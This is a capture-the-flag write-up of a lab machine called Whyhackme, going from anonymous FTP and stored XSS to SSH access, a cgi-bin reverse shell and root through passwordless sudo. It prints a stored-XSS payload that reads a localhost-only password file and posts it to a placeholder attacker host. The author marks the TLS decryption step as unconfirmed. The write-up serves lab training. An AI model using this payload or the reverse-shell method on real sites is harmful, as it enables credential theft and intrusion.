---
title: "Whyhackme"
date: 2026-01-09T21:56:47+00:00
draft: false
categories: [""]
tags: []
---



---

## Reconnaissance

My first step in understanding the target was a rapid `rustscan` to quickly identify any open network ports. This initial sweep revealed three services listening on the host:

-   **Port `21`:** FTP, confirmed by Nmap.
-   **Port `22`:** SSH, confirmed by Nmap.
-   **Port `80`:** HTTP, confirmed by Nmap.

![](/images/Pasted%20image%2020260109151508.png)

To gather more specific information about these services, including their versions, I performed a more in-depth `nmap` scan.

![](/images/Pasted%20image%2020260109151629.png)

Nmap identified FTP, SSH, and Apache HTTP on those ports.

---

## Service enumeration

I inspected FTP and HTTP for files and application routes.

### FTP

I began by exploring the FTP server on port 21. The FTP service accepted anonymous login.

![](/images/Pasted%20image%2020260109152558.png)

Within the FTP directory, a file named `update.txt` immediately caught my attention. The file mentioned a compromised `mike` account and pointed to a credential file at `127.0.0.1/dir/pass.txt`. That path directed the web investigation.

### HTTP

Navigating to the target's IP address in a web browser, I encountered a static webpage.

![](/images/Pasted%20image%2020260109152909.png)

The page source referenced `blog.php`.

![](/images/Pasted%20image%2020260109152924.png)

Visiting `blog.php` led me to a blog page, which, in turn, contained another link, this time to a login page.

![](/images/Pasted%20image%2020260109153620.png)

![](/images/Pasted%20image%2020260109153638.png)
![](/images/Pasted%20image%2020260109153719.png)

Common credentials failed, so I enumerated additional PHP routes.

Employing fuzzing techniques to discover hidden directories and pages with `.php` extensions, I uncovered a `registration.php` page.

![](/images/Pasted%20image%2020260109181006.png)

Accessing this page presented a form allowing me to create a new user account by providing a desired username and password.

![](/images/Pasted%20image%2020260109181031.png)

![](/images/Pasted%20image%2020260109181217.png)

Upon successfully creating an account, I gained the ability to post comments on the blog.

![](/images/Pasted%20image%2020260109181531.png)

---

## Stored XSS and credential disclosure

Initial tests of the comment functionality did not produce a useful result.

![](/images/Pasted%20image%2020260109183547.png)

However, recalling the information from `update.txt` – specifically, the statement that the file was "only accessible by localhost (127.0.0.1), so nobody else can view it except for me or people with access to the common account" – sparked a new idea. The note suggested that a user with localhost access might view blog content; this became a hypothesis to test with stored XSS.

My hypothesis was to inject a malicious JavaScript payload not into the comment body, but into the username field during registration. If the username was displayed on the blog page, and the admin viewed it, the script would execute from the admin's `localhost` context.

I tested this theory by registering with a simple XSS payload as the username.

![](/images/Pasted%20image%2020260109184540.png)

The test script executed when the stored username was displayed, confirming stored XSS in the lab.

Now, my objective was to craft a payload that would retrieve the `pass.txt` file (located at `http://127.0.0.1/dir/pass.txt` as per `update.txt`) and exfiltrate its contents to my attacker machine. The payload depended on execution in a browser with access to the localhost-only resource. The original notes do not establish the exact origin or browser security settings.

The malicious JavaScript payload was designed to fetch the content of `http://127.0.0.1/dir/pass.txt` and then `POST` it to a listener on my attacker machine:

```js
<script>fetch("http://127.0.0.1/dir/pass.txt").then(x => x.text()).then(y => fetch("http://<ATTACKER_IP>:<ATTACKER_PORT>", {method: "POST", body:y}));</script>
```

Before registering with this payload (using my attacker IP and a chosen port), I set up a `netcat` listener on my machine to capture the incoming data.

![](/images/Pasted%20image%2020260109195514.png)

After registering a new user with the XSS payload as the username and posting a comment, I waited. Within a short period, my `netcat` listener received a callback, delivering the credentials from `pass.txt`. The credentials were `jack:WhyIsMyPasswordSoStrongIDK`.

---

## SSH access

With the `jack:WhyIsMyPasswordSoStrongIDK` credentials successfully exfiltrated, I proceeded to attempt an SSH login to the target machine.

![](/images/Pasted%20image%2020260109200204.png)

The login was successful, granting me a shell as the `jack` user. A quick check confirmed the presence of the user flag, confirming user-level access.

![](/images/Pasted%20image%2020260109201746.png)

![](/images/Pasted%20image%2020260109202105.png)

---

## Privilege escalation

With user access established, my next objective was to escalate privileges to `root`.

### Local evidence

After executing `linpeas`, a script designed to enumerate potential privilege escalation vectors, I discovered files named `urgent.txt` and capture.pcap files.

![](/images/Pasted%20image%2020260109202554.png)

The content of `urgent.txt` was highly informative. It described a security incident where files within the `/cgi-bin` directory could not be removed, even by the root user. This was a lead for further investigation.

![](/images/Pasted%20image%2020260109203038.png)

I confirmed this observation by attempting to remove a file in `/cgi-bin`, encountering the same inability to change directory into it.

### Port 41312 and packet capture

Further investigation, specifically examining the `iptables` rules, revealed an inbound connection rule for port `41312`.

![](/images/Pasted%20image%2020260109204319.png)

I inspected that port and the packet capture under `/opt`. The files in /opt also mentioned a `pcap` file, which I downloaded to my local machine for analysis.

![](/images/Pasted%20image%2020260109204911.png)

An initial attempt to connect to port `41312` directly from the target machine resulted in a "Bad Request" error.

![](/images/Pasted%20image%2020260109205449.png)

![](/images/Pasted%20image%2020260109205943.png)

The service on port `41312` used TLS.

![](/images/Pasted%20image%2020260109205650.png)

I searched Apache’s certificate configuration while investigating the encrypted packet capture. The original note names `/etc/apache2/certs/apache-certificate.crt`; a public certificate alone cannot decrypt TLS traffic, so the exact key material and decryption method need verification.

![](/images/Pasted%20image%2020260109210645.png)

![](/images/Pasted%20image%2020260109211341.png)

I downloaded the file identified in the original notes for analysis.

![](/images/Pasted%20image%2020260109211714.png)

The recorded Wireshark configuration is shown below. The notes do not establish whether a private key or a session key log was available.

![](/images/Pasted%20image%2020260109212038.png)

The subsequent HTTP view in the capture showed a request to `/cgi-bin/` with a command in the query string: a `GET` request to `/cgi-bin/`  containing a command embedded in the query string. That request suggested a command execution route, which I tested separately.

![](/images/Pasted%20image%2020260109212303.png)

![](/images/Pasted%20image%2020260109212447.png)

### Command execution and root access

The packet capture pointed to a `/cgi-bin/` command execution path. I reproduced the request with a callback payload. I crafted my own reverse shell payload, mirroring the attacker's technique, but configured to connect back to my listener.

![](/images/Pasted%20image%2020260109212933.png)

I then URL-encoded this payload to ensure it was correctly interpreted when sent as part of an HTTP request.

![](/images/Pasted%20image%2020260109213009.png)

With a `netcat` listener active on my machine, I sent the crafted `GET` request to `/cgi-bin/` with my URL-encoded payload.

The request returned a reverse shell running as `www-data`.

![](/images/Pasted%20image%2020260109213135.png)

`sudo -l` showed that `www-data` could run commands as other users without a password.

This meant a straightforward path to root:

```bash
sudo su
```

The command returned a root shell, and I retrieved the final flag.

![](/images/Pasted%20image%2020260109213455.png)

## Outcome

Anonymous FTP exposed a localhost-only credential hint. Stored XSS disclosed an SSH credential, while the packet capture led to a `/cgi-bin/` execution path. Passwordless `sudo` from `www-data` provided root access. The TLS decryption step requires confirmation from the original capture and key material.

